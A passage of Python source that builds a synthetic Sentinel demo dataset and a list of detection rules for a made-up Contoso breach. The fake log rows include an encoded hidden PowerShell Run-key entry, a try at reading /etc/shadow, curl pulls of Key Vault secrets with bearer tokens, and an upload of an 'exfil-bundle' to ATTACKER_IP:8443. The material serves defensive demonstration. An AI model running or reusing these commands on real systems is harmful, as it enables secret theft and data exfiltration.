            "EventResult": "Success" if r["DeviceAction"] == "allow" else "Failure",
            "DstBytes": r["ReceivedBytes"],
            "DvcHostname": r["Computer"],
            "Type": "CommonSecurityLog",
        })

    asim_auth_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": r["TimeGenerated"],
            "EventVendor": "Microsoft",
            "EventProduct": "Entra ID",
            "TargetUsername": r["UserPrincipalName"],
            "UserPrincipalName": r["UserPrincipalName"],
            "SrcIpAddr": r["IPAddress"],
            "EventResult": "Success" if r["ResultType"] == "0" else "Failure",
            "EventResultDetails": r["ResultDescription"],
            "TargetAppName": r["AppDisplayName"],
            "Type": "SigninLogs",
        }
        for r in signin_rows
    ]

    asim_proc_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": r["TimeGenerated"],
            "EventVendor": "Microsoft",
            "EventProduct": "Defender for Endpoint",
            "DvcHostname": r["DeviceName"],
            "ActorUsername": r["AccountUpn"] or r["AccountName"],
            "TargetProcessName": r["FileName"],
            "TargetProcessCommandLine": r["ProcessCommandLine"],
            "ActingProcessName": r["InitiatingProcessFileName"],
            "TargetProcessSHA256": r["SHA256"],
            "Type": "DeviceProcessEvents",
        }
        for r in proc_rows
    ]

    cloud_app_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(hours=1, minutes=48),
            "Application": "Microsoft SharePoint Online",
            "ActionType": "FileDownloaded",
            "AccountDisplayName": VICTIM_UPN,
            "AccountId": VICTIM_UPN,
            "AccountObjectId": "00000000-0000-4000-8000-00000000c000",
            "IPAddress": ATTACKER_IP,
            "CountryCode": "NL",
            "ObjectName": "Azure-KeyVault-Runbook.docx",
            "IsAdminOperation": False,
            "IsAnonymousProxy": True,
            "RawEventData": {"UserId": VICTIM_UPN, "ClientIP": ATTACKER_IP},
        },
        {
            "TimeGenerated": ago(minutes=54),
            "Application": "Microsoft SharePoint Online",
            "ActionType": "FileDownloaded",
            "AccountDisplayName": "Elena Rostova",
            "AccountId": "ciso@contoso.com",
            "AccountObjectId": "00000000-0000-4000-8000-00000000c150",
            "IPAddress": "198.51.100.133",
            "CountryCode": "RO",
            "ObjectName": "Q4-Board-MA-Target-Valuation.xlsx",
            "IsAdminOperation": False,
            "IsAnonymousProxy": True,
            "RawEventData": {"UserId": "ciso@contoso.com", "ClientIP": "198.51.100.133"},
        },
        {
            "TimeGenerated": ago(minutes=51),
            "Application": "Microsoft Exchange Online",
            "ActionType": "New-InboxRule",
            "AccountDisplayName": "Elena Rostova",
            "AccountId": "ciso@contoso.com",
            "AccountObjectId": "00000000-0000-4000-8000-00000000c150",
            "IPAddress": "198.51.100.133",
            "CountryCode": "RO",
            "ObjectName": "Silence-Security-Alerts-Rule",
            "IsAdminOperation": True,
            "IsAnonymousProxy": True,
            "RawEventData": {
                "UserId": "ciso@contoso.com",
                "ClientIP": "198.51.100.133",
                "SubjectContainsWords": ["Sentinel", "MFA", "Security"],
                "MoveToFolder": "RSS Subscriptions",
            },
        },
    ]
    spn_signin_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(hours=1, minutes=42),
            "ServicePrincipalName": "contoso-entra-sync-spn",
            "ServicePrincipalId": "00000000-0000-4000-8000-000000005901",
            "AppId": "00000000-0000-4000-8000-00000000a901",
            "IPAddress": ATTACKER_IP,
            "ResultType": "0",
            "ResourceDisplayName": "Azure Key Vault",
        },
    ]

    gcp_audit_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(hours=20, minutes=16),
            "ProjectId": "contoso-analytics-prod",
            "ServiceName": "iam.googleapis.com",
            "MethodName": "google.iam.admin.v1.CreateServiceAccountKey",
            "ResourceName": "projects/contoso-analytics-prod/serviceAccounts/prod-bq-exporter@contoso-analytics-prod.iam.gserviceaccount.com",
            "PrincipalEmail": VICTIM_UPN,
            "CallerIp": ATTACKER_IP,
            "CallerSuppliedUserAgent": "gcloud-python/1.14.0",
            "Severity": "NOTICE",
            "StatusMessage": "OK",
        },
        {
            "TimeGenerated": ago(hours=20, minutes=8),
            "ProjectId": "contoso-analytics-prod",
            "ServiceName": "bigquery.googleapis.com",
            "MethodName": "jobservice.insert",
            "ResourceName": "projects/contoso-analytics-prod/datasets/customer_ledger/tables/pii_exports",
            "PrincipalEmail": "prod-bq-exporter@contoso-analytics-prod.iam.gserviceaccount.com",
            "CallerIp": ATTACKER_IP,
            "CallerSuppliedUserAgent": "gcloud-python/1.14.0",
            "Severity": "INFO",
            "StatusMessage": "OK",
        },
    ]
    for idx in range(12):
        gcp_audit_rows.append({
            "TimeGenerated": ago(hours=idx + 4, minutes=25),
            "ProjectId": "contoso-analytics-prod",
            "ServiceName": "storage.googleapis.com",
            "MethodName": "storage.objects.list",
            "ResourceName": "projects/_/buckets/contoso-etl-staging",
            "PrincipalEmail": "composer-airflow@contoso-analytics-prod.iam.gserviceaccount.com",
            "CallerIp": "34.120.10.18",
            "CallerSuppliedUserAgent": "google-cloud-sdk",
            "Severity": "INFO",
            "StatusMessage": "OK",
        })

    registry_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(days=6, hours=3, minutes=14),
            "DeviceId": "dev-az-vmjump01",
            "DeviceName": JUMP_HOST,
            "ActionType": "RegistryValueSet",
            "RegistryKey": r"HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
            "RegistryValueName": "AzureSyncHelper",
            "RegistryValueData": r"powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
            "InitiatingProcessAccountName": "alex",
            "InitiatingProcessFileName": "powershell.exe",
            "InitiatingProcessCommandLine": "powershell.exe -NoProfile -WindowStyle Hidden",
        },
        {
            "TimeGenerated": ago(hours=1, minutes=47),
            "DeviceId": "dev-az-vmjump01",
            "DeviceName": JUMP_HOST,
            "ActionType": "RegistryValueSet",
            "RegistryKey": r"HKEY_CURRENT_USER\Software\Microsoft\Terminal Server Client\Servers\kv-mgmt-01",
            "RegistryValueName": "UsernameHint",
            "RegistryValueData": VICTIM_UPN,
            "InitiatingProcessAccountName": "alex",
            "InitiatingProcessFileName": "mstsc.exe",
            "InitiatingProcessCommandLine": "mstsc.exe /v:kv-mgmt-01",
        },
    ]

    syslog_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(hours=3, minutes=2),
            "Computer": VICTIM_HOST,
            "HostIP": VICTIM_AWS_IP,
            "Facility": "authpriv",
            "SeverityLevel": "warning",
            "ProcessName": "sudo",
            "SyslogMessage": "appuser : command not allowed ; TTY=unknown ; PWD=/opt/contoso ; USER=root ; COMMAND=/bin/cat /etc/shadow",
        },
        {
            "TimeGenerated": ago(hours=1, minutes=51),
            "Computer": JUMP_HOST,
            "HostIP": "10.10.4.25",
            "Facility": "auth",
            "SeverityLevel": "info",
            "ProcessName": "sshd",
            "SyslogMessage": f"Accepted publickey for alex from {ATTACKER_IP} port 53210 ssh2",
        },
        {
            "TimeGenerated": ago(minutes=25),
            "Computer": AZURE_VM_HOST,
            "HostIP": AZURE_VM_IP,
            "Facility": "auth",
            "SeverityLevel": "info",
            "ProcessName": "sshd",
            "SyslogMessage": f"Accepted publickey for azureuser from 10.10.4.25 port 49812 ssh2 (forwarded session from {ATTACKER_IP})",
        },
        {
            "TimeGenerated": ago(minutes=4),
            "Computer": AZURE_VM_HOST,
            "HostIP": AZURE_VM_IP,
            "Facility": "daemon",
            "SeverityLevel": "warning",
            "ProcessName": "az-collector.sh",
            "SyslogMessage": f"Outbound TLS bundle upload completed: /tmp/.cache/exfil-bundle-q4.tar.gz (184549376 bytes) -> https://{ATTACKER_IP}:8443/upload/contoso-batch",
        },
    ]
    for idx in range(16):
        syslog_rows.append({
            "TimeGenerated": ago(hours=idx + 1, minutes=12),
            "Computer": "ama-linux-collector-01",
            "HostIP": "10.10.0.5",
            "Facility": "daemon",
            "SeverityLevel": "info",
            "ProcessName": "rsyslogd",
            "SyslogMessage": f"imtcp: forwarder queue healthy batch={100 + idx}",
        })

    k8s_audit_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(hours=4, minutes=16),
            "ClusterName_s": "eks-prod-us-east-1",
            "Namespace_s": "payments-ns",
            "PodName_s": "payments-worker-7c9d",
            "Verb_s": "create",
            "Resource_s": "pods/exec",
            "Command_s": "/tmp/.cache/cmdLauncher --recon --imds-probe",  # noqa: S108  # nosec B108
            "User_s": "system:serviceaccount:payments-ns:payments-deployer",
            "SourceIP_s": "198.51.100.133",
            "ResponseStatus_d": 101,
        },
        {
            "TimeGenerated": ago(hours=4, minutes=14),
            "ClusterName_s": "eks-prod-us-east-1",
            "Namespace_s": "kube-system",
            "PodName_s": "coredns-6f8b",
            "Verb_s": "get",
            "Resource_s": "secrets",
            "Command_s": "",
            "User_s": "system:serviceaccount:payments-ns:payments-deployer",
            "SourceIP_s": "198.51.100.133",
            "ResponseStatus_d": 403,
        },
    ]

    # ------------------------------------------------------------------ 12. Native Azure Storage, Managed Identity, Firewall, Defender & M365
    storage_res_id = f"/subscriptions/{DEMO_SUBSCRIPTION_ID}/resourceGroups/rg-contoso-azure-prod/providers/Microsoft.Storage/storageAccounts/{AZURE_PROD_STORAGE}"
    storage_blob_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(minutes=14),
            "AccountName": AZURE_PROD_STORAGE,
            "OperationName": "ListBlobs",
            "StatusCode": 200,
            "StatusText": "Success",
            "CallerIpAddress": AZURE_VM_IP,
            "AuthenticationType": "OAuth",
            "RequesterObjectId": AZURE_VM_MI_ID,
            "RequesterUpn": AZURE_VM_MI_NAME,
            "Uri": f"https://{AZURE_PROD_STORAGE}.blob.core.windows.net/finance-exports?restype=container&comp=list",
            "ObjectKey": "/stcontosoprodledger/finance-exports",
            "ResponseBodySize": 18420,
            "RequestBodySize": 0,
            "UserAgentHeader": "curl/8.5.0",
            "_ResourceId": storage_res_id,
        },
        {
            "TimeGenerated": ago(minutes=13),
            "AccountName": AZURE_PROD_STORAGE,
            "OperationName": "GetBlob",
            "StatusCode": 200,
            "StatusText": "Success",
            "CallerIpAddress": AZURE_VM_IP,
            "AuthenticationType": "OAuth",
            "RequesterObjectId": AZURE_VM_MI_ID,
            "RequesterUpn": AZURE_VM_MI_NAME,
            "Uri": f"https://{AZURE_PROD_STORAGE}.blob.core.windows.net/finance-exports/payroll-q4-2026-us.parquet",
            "ObjectKey": "/stcontosoprodledger/finance-exports/payroll-q4-2026-us.parquet",
            "ResponseBodySize": 67108864,  # 64.0 MB
            "RequestBodySize": 0,
            "UserAgentHeader": "curl/8.5.0",
            "_ResourceId": storage_res_id,
        },
        {
            "TimeGenerated": ago(minutes=10),
            "AccountName": AZURE_PROD_STORAGE,
            "OperationName": "GetBlob",
            "StatusCode": 200,
            "StatusText": "Success",
            "CallerIpAddress": AZURE_VM_IP,
            "AuthenticationType": "OAuth",
            "RequesterObjectId": AZURE_VM_MI_ID,
            "RequesterUpn": AZURE_VM_MI_NAME,
            "Uri": f"https://{AZURE_PROD_STORAGE}.blob.core.windows.net/kyc-vault/customer-kyc-passport-archive.tar.gz",
            "ObjectKey": "/stcontosoprodledger/kyc-vault/customer-kyc-passport-archive.tar.gz",
            "ResponseBodySize": 96468992,  # 92.0 MB
            "RequestBodySize": 0,
            "UserAgentHeader": "az-collector/1.0 (curl/8.5.0)",
            "_ResourceId": storage_res_id,
        },
        {
            "TimeGenerated": ago(minutes=8),
            "AccountName": AZURE_PROD_STORAGE,
            "OperationName": "GetBlob",
            "StatusCode": 200,
            "StatusText": "Success",
            "CallerIpAddress": ATTACKER_IP,
            "AuthenticationType": "SAS",
            "RequesterObjectId": "",
            "RequesterUpn": "",
            "Uri": f"https://{AZURE_PROD_STORAGE}.blob.core.windows.net/db-backups/azure-prod-sql-delta-20261126.bak?sv=2023-11-03&sig=REDACTED",
            "ObjectKey": "/stcontosoprodledger/db-backups/azure-prod-sql-delta-20261126.bak",
            "ResponseBodySize": 20971520,  # 20.0 MB
            "RequestBodySize": 0,
            "UserAgentHeader": "curl/8.5.0",
            "_ResourceId": storage_res_id,
        },
    ]
    for idx in range(14):
        storage_blob_rows.append({
            "TimeGenerated": ago(hours=idx + 2, minutes=12),
            "AccountName": AZURE_PROD_STORAGE,
            "OperationName": "GetBlob",
            "StatusCode": 200,
            "StatusText": "Success",
            "CallerIpAddress": "10.20.4.50",
            "AuthenticationType": "OAuth",
            "RequesterObjectId": "00000000-0000-4000-8000-00000000a050",
            "RequesterUpn": "spn-synapse-nightly-etl",
            "Uri": f"https://{AZURE_PROD_STORAGE}.blob.core.windows.net/telemetry-rollup/partition-{idx:02d}.parquet",
            "ObjectKey": f"/stcontosoprodledger/telemetry-rollup/partition-{idx:02d}.parquet",
            "ResponseBodySize": 4194304,
            "RequestBodySize": 0,
            "UserAgentHeader": "azsdk-python-storage-blob/12.19.0",
            "_ResourceId": storage_res_id,
        })

    mi_signin_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(minutes=21),
            "ServicePrincipalId": AZURE_VM_MI_ID,
            "ServicePrincipalName": AZURE_VM_MI_NAME,
            "AppId": "00000000-0000-4000-8000-00000000a001",
            "ResourceDisplayName": "Azure Key Vault",
            "ResourceIdentity": "https://vault.azure.net",
            "ResultType": "0",
            "ResultDescription": "Success",
            "IPAddress": AZURE_VM_IP,
            "CorrelationId": "00000000-0000-4000-8000-00000000c821",
        },
        {
            "TimeGenerated": ago(minutes=20),
            "ServicePrincipalId": AZURE_VM_MI_ID,
            "ServicePrincipalName": AZURE_VM_MI_NAME,
            "AppId": "00000000-0000-4000-8000-00000000a001",
            "ResourceDisplayName": "Azure Storage",
            "ResourceIdentity": "https://storage.azure.com/",
            "ResultType": "0",
            "ResultDescription": "Success",
            "IPAddress": AZURE_VM_IP,
            "CorrelationId": "00000000-0000-4000-8000-00000000c822",
        },
        {
            "TimeGenerated": ago(minutes=15),
            "ServicePrincipalId": AZURE_VM_MI_ID,
            "ServicePrincipalName": AZURE_VM_MI_NAME,
            "AppId": "00000000-0000-4000-8000-00000000a001",
            "ResourceDisplayName": "Windows Azure Service Management API",
            "ResourceIdentity": "https://management.azure.com/",
            "ResultType": "0",
            "ResultDescription": "Success",
            "IPAddress": ATTACKER_IP,
            "CorrelationId": "00000000-0000-4000-8000-00000000c823",
        },
    ]

    device_file_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(minutes=18),
            "DeviceId": "dev-az-vm00001",
            "DeviceName": AZURE_VM_HOST,
            "ActionType": "FileCreated",
            "FileName": "kv-secrets.json",
            "FolderPath": "/tmp/.cache/kv-secrets.json",  # noqa: S108  # nosec B108
            "FileSize": 4892,
            "SHA256": "11223344556677889900aabbccddeeff11223344556677889900aabbccddeeff",
            "InitiatingProcessAccountName": "azureuser",
            "InitiatingProcessFileName": "curl",
            "InitiatingProcessCommandLine": f'curl -s -H "Authorization: Bearer $MI_KV_TOKEN" "https://{AZURE_PROD_KV}.vault.azure.net/secrets/sql-prod-tde-protector?api-version=7.4" -o /tmp/.cache/kv-secrets.json',
        },
        {
            "TimeGenerated": ago(minutes=13),
            "DeviceId": "dev-az-vm00001",
            "DeviceName": AZURE_VM_HOST,
            "ActionType": "FileCreated",
            "FileName": "payroll-q4-2026-us.parquet",
            "FolderPath": "/tmp/.cache/payroll-q4-2026-us.parquet",  # noqa: S108  # nosec B108
            "FileSize": 67108864,
            "SHA256": "223344556677889900aabbccddeeff00223344556677889900aabbccddeeff00",
            "InitiatingProcessAccountName": "azureuser",
            "InitiatingProcessFileName": "curl",
            "InitiatingProcessCommandLine": f'curl -s -H "x-ms-version: 2023-11-03" -H "Authorization: Bearer $MI_BLOB_TOKEN" "https://{AZURE_PROD_STORAGE}.blob.core.windows.net/finance-exports/payroll-q4-2026-us.parquet" -o /tmp/.cache/payroll-q4-2026-us.parquet',
        },
        {
            "TimeGenerated": ago(minutes=10),
            "DeviceId": "dev-az-vm00001",
            "DeviceName": AZURE_VM_HOST,
            "ActionType": "FileCreated",
            "FileName": "customer-kyc-passport-archive.tar.gz",
            "FolderPath": "/tmp/.cache/customer-kyc-passport-archive.tar.gz",  # noqa: S108  # nosec B108
            "FileSize": 96468992,
            "SHA256": "3344556677889900aabbccddeeff00113344556677889900aabbccddeeff0011",
            "InitiatingProcessAccountName": "azureuser",
            "InitiatingProcessFileName": "bash",
            "InitiatingProcessCommandLine": "bash /tmp/.cache/az-collector.sh",
        },
        {
            "TimeGenerated": ago(minutes=6),
            "DeviceId": "dev-az-vm00001",
            "DeviceName": AZURE_VM_HOST,
            "ActionType": "FileCreated",
            "FileName": "exfil-bundle-q4.tar.gz",
            "FolderPath": "/tmp/.cache/exfil-bundle-q4.tar.gz",  # noqa: S108  # nosec B108
            "FileSize": 184549376,
            "SHA256": "7d9a8b1c2e3f4a5b6c7d8e9f00112233445566778899aabbccddeeff11223344",
            "InitiatingProcessAccountName": "azureuser",
            "InitiatingProcessFileName": "tar",
            "InitiatingProcessCommandLine": "tar -czf /tmp/.cache/exfil-bundle-q4.tar.gz /tmp/.cache/payroll-q4-2026-us.parquet /tmp/.cache/customer-kyc-passport-archive.tar.gz /tmp/.cache/azure-prod-sql-delta-20261126.bak /tmp/.cache/kv-secrets.json",
        },
    ]

    device_logon_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(minutes=25),
            "DeviceId": "dev-az-vm00001",
            "DeviceName": AZURE_VM_HOST,
            "ActionType": "LogonSuccess",
            "LogonType": "RemoteInteractive",
            "AccountName": "azureuser",
            "AccountDomain": AZURE_VM_HOST,
            "RemoteIP": "10.10.4.25",
            "RemotePort": 49812,
            "RemoteDeviceName": JUMP_HOST,
            "Protocol": "Ssh",
        },
        {
            "TimeGenerated": ago(hours=1, minutes=51),
            "DeviceId": "dev-az-vmjump01",
            "DeviceName": JUMP_HOST,
            "ActionType": "LogonSuccess",
            "LogonType": "RemoteInteractive",
            "AccountName": "alex",
            "AccountDomain": "CONTOSO",
            "RemoteIP": ATTACKER_IP,
            "RemotePort": 53210,
            "RemoteDeviceName": "",
            "Protocol": "Rdp",
        },
    ]

    device_info_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(minutes=10),
            "DeviceId": "dev-az-vm00001",
            "DeviceName": AZURE_VM_HOST,
            "PublicIP": "20.119.44.18",
            "OSPlatform": "UbuntuLinux",
            "OSVersion": "22.04",
            "CloudPlatform": "Azure",
            "SubscriptionId": DEMO_SUBSCRIPTION_ID,
            "MachineGroup": "Prod-Azure-Data-Tier",
            "ExposureLevel": "High",
        },
        {
            "TimeGenerated": ago(minutes=12),
            "DeviceId": "dev-az-vmjump01",
            "DeviceName": JUMP_HOST,
            "PublicIP": "20.119.40.10",
            "OSPlatform": "WindowsServer2022",
            "OSVersion": "10.0.20348",
            "CloudPlatform": "Azure",
            "SubscriptionId": DEMO_SUBSCRIPTION_ID,
            "MachineGroup": "Corp-Bastion-Tier",
            "ExposureLevel": "Medium",
        },
        {
            "TimeGenerated": ago(minutes=15),
            "DeviceId": "dev-ec2-0987fedc",
            "DeviceName": VICTIM_HOST,
            "PublicIP": "54.210.88.19",
            "OSPlatform": "Linux",
            "OSVersion": "AmazonLinux2023",
            "CloudPlatform": "AWS",
            "SubscriptionId": "",
            "MachineGroup": "Prod-AWS-API-Workers",
            "ExposureLevel": "High",
        },
    ]

    azfw_net_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(minutes=4),
            "Protocol": "TCP",
            "SourceIp": AZURE_VM_IP,
            "SourcePort": 52110,
            "DestinationIp": ATTACKER_IP,
            "DestinationPort": 8443,
            "Action": "Allow",
            "RuleCollection": "rc-azure-prod-egress",
            "Rule": "Allow-Temp-Diag-8443",
            "SentBytes": 184612480,  # 176.06 MB outbound exfiltration!
            "ReceivedBytes": 14820,
        },
        {
            "TimeGenerated": ago(minutes=11),
            "Protocol": "TCP",
            "SourceIp": AZURE_VM_IP,
            "SourcePort": 51988,
            "DestinationIp": ATTACKER_IP,
            "DestinationPort": 8080,
            "Action": "Allow",
            "RuleCollection": "rc-azure-prod-egress",
            "Rule": "Allow-Outbound-HTTP-Temp",
            "SentBytes": 1240,
            "ReceivedBytes": 28640,
        },
    ]
    for idx in range(12):
        azfw_net_rows.append({
            "TimeGenerated": ago(hours=idx + 1, minutes=20),
            "Protocol": "TCP",
            "SourceIp": AZURE_VM_IP,
            "SourcePort": 44100 + idx,
            "DestinationIp": "20.150.42.88",
            "DestinationPort": 443,
            "Action": "Allow",
            "RuleCollection": "rc-azure-prod-egress",
            "Rule": "Allow-Azure-Storage-EastUS",
            "SentBytes": 8400,
            "ReceivedBytes": 1048576,
        })

    azfw_app_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(minutes=13),
            "Protocol": "Https",
            "SourceIp": AZURE_VM_IP,
            "SourcePort": 51944,
            "Fqdn": f"{AZURE_PROD_STORAGE}.blob.core.windows.net",
            "TargetUrl": f"https://{AZURE_PROD_STORAGE}.blob.core.windows.net/finance-exports/payroll-q4-2026-us.parquet",
            "Action": "Allow",
            "RuleCollection": "rc-azure-storage-fqdn",
            "Rule": "Allow-Blob-Core-Windows",
        },
        {
            "TimeGenerated": ago(minutes=18),
            "Protocol": "Https",
            "SourceIp": AZURE_VM_IP,
            "SourcePort": 51890,
            "Fqdn": f"{AZURE_PROD_KV}.vault.azure.net",
            "TargetUrl": f"https://{AZURE_PROD_KV}.vault.azure.net/secrets/sql-prod-tde-protector",
            "Action": "Allow",
            "RuleCollection": "rc-azure-keyvault-fqdn",
            "Rule": "Allow-Vault-Azure-Net",
        },
    ]

    office_act_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(minutes=49),
            "OfficeWorkload": "Exchange",
            "Operation": "New-InboxRule",
            "ResultStatus": "Succeeded",
            "UserId": "ciso@contoso.com",
            "ClientIP": "198.51.100.133",
            "OfficeObjectId": "Silence-Security-Alerts-Rule",
            "SourceFileName": "",
            "UserAgent": "python-requests/2.31.0",
        },
        {
            "TimeGenerated": ago(hours=1, minutes=47),
            "OfficeWorkload": "SharePoint",
            "Operation": "FileDownloaded",
            "ResultStatus": "Succeeded",
            "UserId": VICTIM_UPN,
            "ClientIP": ATTACKER_IP,
            "OfficeObjectId": "https://contoso.sharepoint.com/sites/CloudOps/Shared%20Documents/Azure-KeyVault-Runbook.docx",
            "SourceFileName": "Azure-KeyVault-Runbook.docx",
            "UserAgent": "Mozilla/5.0 (X11; Linux x86_64)",
        },
    ]

    sec_event_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(hours=1, minutes=50),
            "Computer": JUMP_HOST,
            "EventID": 4624,
            "Activity": "4624 - An account was successfully logged on.",
            "Account": r"CONTOSO\alex",
            "AccountType": "User",
            "LogonType": 10,
            "IpAddress": ATTACKER_IP,
            "Process": "svchost.exe",
            "CommandLine": "",
        },
        {
            "TimeGenerated": ago(minutes=27),
            "Computer": AZURE_SQL_VM,
            "EventID": 4688,
            "Activity": "4688 - A new process has been created.",
            "Account": r"CONTOSO\svc-sql-backup",
            "AccountType": "User",
            "LogonType": 3,
            "IpAddress": AZURE_VM_IP,
            "Process": "sqlcmd.exe",
            "CommandLine": f'sqlcmd.exe -S localhost -Q "BACKUP DATABASE ContosoLedger TO DISK=\'\\\\{AZURE_PROD_STORAGE}\\azure-prod-sql-delta-20261126.bak\'"',
        },
    ]

    dataset: dict[str, list[dict[str, Any]]] = {
        "AWSVPCFlow": vpc_rows,
        "AWSCloudTrail": cloudtrail_rows,
        "AWSGuardDuty": guardduty_rows,
        "GCPAuditLogs": gcp_audit_rows,
        "SecurityAlert": security_alert_rows,
        "SecurityIncident": incident_rows,
        "SigninLogs": signin_rows,
        "AADNonInteractiveUserSignInLogs": noninteractive_rows,
        "AADServicePrincipalSignInLogs": spn_signin_rows,
        "AADManagedIdentitySignInLogs": mi_signin_rows,
        "AuditLogs": audit_rows,
        "BehaviorAnalytics": ueba_rows,
        "CloudAppEvents": cloud_app_rows,
        "OfficeActivity": office_act_rows,
        "AzureActivity": az_activity_rows,
        "AzureDiagnostics": az_diag_rows,
        "StorageBlobLogs": storage_blob_rows,
        "AZFWNetworkRule": azfw_net_rows,
        "AZFWApplicationRule": azfw_app_rows,
        "DeviceProcessEvents": proc_rows,
        "DeviceNetworkEvents": net_rows,
        "DeviceFileEvents": device_file_rows,
        "DeviceLogonEvents": device_logon_rows,
        "DeviceInfo": device_info_rows,
        "DeviceRegistryEvents": registry_rows,
        "SecurityEvent": sec_event_rows,
        "Syslog": syslog_rows,
        "KubernetesAudit_CL": k8s_audit_rows,
        "CommonSecurityLog": csl_rows,
        "LegacyProxy_CL": legacy_proxy_rows,
        "BasicContainerLogs_CL": basic_container_rows,
        "ThreatIntelIndicators": ti_rows,
        "Watchlist": watchlist_rows,
        "Usage": usage_rows,
        "Heartbeat": heartbeat_rows,
        "_Im_NetworkSession": asim_net_rows,
        "_Im_Authentication": asim_auth_rows,
        "_Im_ProcessEvent": asim_proc_rows,
        **_build_demo_ext_rows(ago),
    }
    if now is None:
        _DATASET_CACHE = (time.monotonic(), dataset)
    return dataset


def list_demo_analytics_rules() -> list[dict[str, Any]]:
    """Synthetic Sentinel Analytics Rules catalog for MITRE Coverage & Rule Tuner.

    Note: ``LegacyProxy_CL`` is intentionally referenced by ZERO rules so Zombie Table
    detection identifies it (42 GB/day billable ingestion with 0 detection coverage).
    """
    base_arm = (
        f"/subscriptions/{DEMO_SUBSCRIPTION_ID}/resourceGroups/{DEMO_RESOURCE_GROUP}"
        f"/providers/Microsoft.OperationalInsights/workspaces/{DEMO_WORKSPACE_ID}"
        "/providers/Microsoft.SecurityInsights/alertRules"
    )
    return [
        {
            "id": f"{base_arm}/rule-cloudpivot-spray-token",
            "name": "rule-cloudpivot-spray-token",
            "display_name": "Password Spray Followed by Anomalous Token Sign-In",
            "description": "Detects multiple failed interactive sign-ins (50126) followed by successful CLI/token sign-in from the same external IP.",
            "severity": "High",
            "enabled": True,
            "query": (
                "SigninLogs\n"
                "| where TimeGenerated > ago(1d)\n"
                "| summarize Failed=countif(ResultType == '50126'), Succeeded=countif(ResultType == '0') by UserPrincipalName, IPAddress\n"
                "| where Failed >= 10 and Succeeded >= 1"
            ),
            "query_frequency": "PT1H",
            "query_period": "P1D",
            "tactics": ["CredentialAccess", "InitialAccess"],
            "techniques": ["T1110", "T1078"],
            "tables_referenced": ["SigninLogs"],
            "false_positive_count_30d": 0,
            "true_positive_count_30d": 2,
        },
        {
            "id": f"{base_arm}/rule-ec2-imds-credential-harvest",
            "name": "rule-ec2-imds-credential-harvest",
            "display_name": "EC2 IMDSv1 Credential Harvest via cURL",
            "description": "Detects web/application worker processes spawning curl or wget against 169.254.169.254 IAM metadata.",
            "severity": "High",
            "enabled": True,
            "query": (
                "DeviceProcessEvents\n"
                "| where TimeGenerated > ago(1d)\n"
                "| where ProcessCommandLine has '169.254.169.254' and ProcessCommandLine has 'security-credentials'"
            ),
            "query_frequency": "PT15M",
            "query_period": "PT1H",
            "tactics": ["CredentialAccess"],
            "techniques": ["T1552.005"],
            "tables_referenced": ["DeviceProcessEvents"],
            "false_positive_count_30d": 0,
            "true_positive_count_30d": 1,
        },
        {
            "id": f"{base_arm}/rule-keyvault-secretget-burst",
            "name": "rule-keyvault-secretget-burst",
            "display_name": "Suspicious Azure Key Vault SecretGet Burst",
            "description": "Detects rapid SecretGet / SecretList enumeration against Azure Key Vault from non-service IPs.",
            "severity": "High",
            "enabled": True,
            "query": (
                "AzureDiagnostics\n"
                "| where TimeGenerated > ago(1h)\n"
                "| where ResourceProvider == 'MICROSOFT.KEYVAULT' and OperationName == 'SecretGet'\n"
                "| summarize SecretReads=count(), Vaults=make_set(Resource, 5) by CallerIPAddress, identity_claim_upn_s\n"
                "| where SecretReads >= 5"
            ),
            "query_frequency": "PT15M",
            "query_period": "PT1H",
            "tactics": ["CredentialAccess", "Discovery"],
            "techniques": ["T1555.006", "T1580"],
            "tables_referenced": ["AzureDiagnostics"],
            "false_positive_count_30d": 1,
            "true_positive_count_30d": 1,
        },
        {
            "id": f"{base_arm}/rule-aws-s3-enumeration",
            "name": "rule-aws-s3-enumeration",
            "display_name": "Suspicious AWS S3 Enumeration",
            "description": "Alerts on AWS CloudTrail ListBuckets followed by GetObject bursts. Currently noisy due to un-excluded Nightly BackupRole.",
            "severity": "Low",
            "enabled": True,
            "query": (
                "AWSCloudTrail\n"
                "| where TimeGenerated > ago(1d)\n"
                "| where EventSource == 's3.amazonaws.com' and EventName in ('ListBuckets', 'GetObject')\n"
                "| summarize Events=count(), Actions=make_set(EventName, 5) by SourceIpAddress, UserIdentityArn"
            ),
            "query_frequency": "P1D",
            "query_period": "P1D",
            "tactics": ["Discovery", "Collection"],
            "techniques": ["T1619", "T1530"],
            "tables_referenced": ["AWSCloudTrail"],
            "false_positive_count_30d": 10,
            "true_positive_count_30d": 1,
        },
        {
            "id": f"{base_arm}/rule-ti-ip-match",
            "name": "rule-ti-ip-match",
            "display_name": "Threat Intelligence Indicator Match — IP Address",
            "description": "Matches active ThreatIntelIndicators against AWSVPCFlow, SigninLogs, and CommonSecurityLog.",
            "severity": "High",
            "enabled": True,
            "query": (
                "ThreatIntelIndicators\n"
                "| where IsActive == true and isnotempty(NetworkIP)"
            ),
            "query_frequency": "PT1H",
            "query_period": "P1D",
            "tactics": ["CommandAndControl"],
            "techniques": ["T1071"],
            "tables_referenced": ["ThreatIntelIndicators", "AWSVPCFlow", "SigninLogs", "CommonSecurityLog"],
            "false_positive_count_30d": 0,
            "true_positive_count_30d": 1,
        },
        {
            "id": f"{base_arm}/rule-okta-sso-role-elevation",
